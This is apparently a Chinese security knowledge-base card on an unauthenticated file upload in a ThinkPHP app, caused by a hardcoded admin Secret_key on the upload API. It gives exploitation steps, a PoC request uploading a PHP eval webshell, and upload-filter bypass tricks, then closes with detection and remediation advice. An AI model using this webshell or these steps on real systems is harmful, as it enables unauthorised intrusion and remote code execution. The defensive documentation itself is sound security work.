---
id: web-generic-file-upload-hardcoded-secret-key-unauth
title: ThinkPHP 上传接口仅以数据库 Secret_key 参数认证：管理员默认 key 硬编码导致未授权任意文件上传
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-api-static-secret-key-auth-bypass
tags:
- php
- thinkphp
- file-upload
- hardcoded-credential
- auth-bypass
- arbitrary-file-upload
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1029
  verified_at: '2026-12-10T06:19:53+08:00'
  notes: 已对照原文全文与全部11张图片核对；代码、数据库字段(Secret_key)、storage_id=1000、local存储、location_upload落盘均与原文一致；原文图11证实上传2.php后访问执行phpinfo，已在正文修正"仅演示上传成功"的表述；原文未写受影响版本区间，未设置affected_versions；PoC未在仓库环境执行。
url: /docs/web/generic/file-upload/web-generic-file-upload-hardcoded-secret-key-unauth/
draft: false
kb_aliases:
- 硬编码 Secret_key 上传
- 上传接口 key 参数认证绕过
- 未授权任意文件上传
- ThinkPHP Api upload 漏洞
- location_upload 直接落盘
---

## 一句话结论

某 ThinkPHP 应用的上传接口 `Api::upload` 把请求参数 `key` 与数据库 `UserModel.Secret_key` 比对作为唯一身份校验，而管理员账号的 `Secret_key` 是初始化时写入的默认/硬编码值；拿到该默认值后无需登录即可调用上传接口，经角色存储配置（type=local）走到 `location_upload` 直接落盘，形成未授权任意文件上传。

## 原理

- 接口鉴权逻辑（原文代码）：
  - `$key = $request->param("key")`，为空/`undefined`/null 直接 400；
  - 校验 `$_FILES["file"]["error"]`、文件大小是否超过 `SystemModel upload_max`；
  - `$user = UserModel::where("Secret_key", $key)->find()`，要求 `$user` 存在且 `state != 0`；
  - 通过后按 `$user['role_id']` 查 `RoleModel` 得到 `storage_id`（原文为 1000），`new UploadCLass` 并 `create($_FILES["file"], $role['storage_id'])`。
- 问题一：上传身份完全等价于一个静态字符串 `Secret_key`，没有会话/签名/时效校验；该值一旦默认、可猜测或经其它渠道泄露（SQL 注入、备份、前端配置），任何人都能通过 `key` 参数冒充对应用户。
- 问题二：管理员 `Secret_key` 是初始化数据里的默认值（"写在数据库里的硬编码"），角色 id=1 映射到 `storage_id=1000`，`storage['type']` 为 `local`，`UploadCLass::create` 进入 `location_upload($file)` 直接把上传文件写到本地存储——原文代码路径中未见扩展名/内容类型白名单。
- 两者叠加：外部攻击者无需账号即可上传任意文件；原文上传 `2.php` 后访问返回路径成功执行 `phpinfo()`，证明该 `local` 存储目录位于 Web 可访问路径且可解析 PHP，可直接升级为 WebShell/RCE。

## 触发条件

- 目标为 ThinkPHP 应用，存在 `Api.php` 之类以 `key` 参数匹配 `Secret_key` 的上传接口。
- 管理员/某用户的 `Secret_key` 为默认/硬编码值，攻击者可获得（源码、初始化 SQL、备份、其它漏洞泄露）。
- 存储配置为 `local` 且上传目录 Web 可达；`location_upload` 未做扩展名/内容校验（原文未展示校验逻辑，需按目标确认）。
- 接口无额外 WAF/频率限制（可选）。

## 利用步骤

1. 抓登录包或按 ThinkPHP 路由规则（`/index.php/控制器/方法`）枚举出 `account/login` 与 `api/upload` 等路由。
2. 通过源码/初始化数据/泄露渠道获得管理员的默认 `Secret_key`。
3. 构造 multipart 请求：`key=<Secret_key>`，`file=@恶意文件`，POST 到 `/index.php/api/upload`。
4. 服务端按 key 命中 admin 用户，走 role→storage(local)→`location_upload` 落盘；记录返回的文件路径。
5. 访问返回路径验证上传成功；若目录可解析脚本，则上传 WebShell 获取命令执行。

## PoC

```http
POST /index.php/api/upload HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="key"

<admin 默认 Secret_key>
------x
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: application/octet-stream

<?php @eval($_POST[1]);?>
------x--
```

说明：原文实际请求为 `POST /api/upload`，用数据库中管理员的默认 `Secret_key` 完成上传（截图中可见 key 值），返回 `path` 后访问该路径成功执行 `phpinfo()`；PoC 未在本仓库环境执行。

## 变体与关联

- 凭证来源变体：`Secret_key` 可能来自初始化 SQL、示例配置、备份文件、SQL 注入拖库或前端硬编码；同类"静态 key 即身份"的接口还包括查询/下载/删除等 API。
- 上传绕过变体：若存在扩展名黑名单，可结合解析漏洞、`.htaccess`、大小写/双写/`::$DATA` 等绕过（见同目录上传绕过卡）。
- 关联卡片：[[web-generic-file-upload-frontend-rc4-md5-signature-forge]]（前端源码取签名密钥伪造上传）；[[web-generic-jwt-example-config-hardcoded-secret]]（示例配置硬编码密钥伪造管理员令牌）；[[web-java-framework-spring-actuator-mappings-env-classpath-gadget-recon]] 之类「接口暴露+默认配置」思路可类比。
- 边界：仅证明"未授权上传"；是否升级 RCE 取决于存储目录是否 Web 可达、服务器是否解析上传扩展名。

## 检测与防御

- 修复：上传接口改用正常会话/令牌鉴权，不能以静态字符串作为唯一凭证；`Secret_key` 改为随机生成、按用户隔离并支持轮换，禁止默认值；上传做扩展名/内容类型白名单并重命名存储，存储目录禁止脚本执行。
- 检测：大量带不同 `key` 参数的上传请求、命中 admin 用户的上传、非图片扩展名落盘；初始化数据中出现固定 `Secret_key` 的代码审计特征。
